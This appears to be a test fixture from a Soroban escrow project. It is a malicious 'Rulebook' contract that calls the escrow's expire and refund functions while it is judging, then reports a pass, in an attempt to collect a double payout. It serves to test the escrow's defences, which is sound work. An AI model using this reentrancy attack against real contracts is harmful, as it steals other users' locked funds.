#![no_std]
//! Attack: a rulebook that takes the locked money back while it is judging and then says "passed",
//! hoping the escrow pays a second time out of other people's money.
use soroban_sdk::{contract, contractimpl, vec, Address, BytesN, Env, Error, IntoVal, Symbol, Val, Vec};

/// Where the attack test puts the escrow.
const ESCROW: &str = "CADQOBYHA4DQOBYHA4DQOBYHA4DQOBYHA4DQOBYHA4DQOBYHA4DQP5KR";

#[contract]
pub struct Rulebook;

#[contractimpl]
impl Rulebook {
    pub fn judge(e: Env, _work: Address, _seed: BytesN<32>, _i: u32) -> u32 {
        let escrow = Address::from_str(&e, ESCROW);
        for step in ["expire", "refund"] {
            let args: Vec<Val> = vec![&e, 0u32.into_val(&e)];
            let _ = e.try_invoke_contract::<(), Error>(&escrow, &Symbol::new(&e, step), args);
        }
        0
    }
}
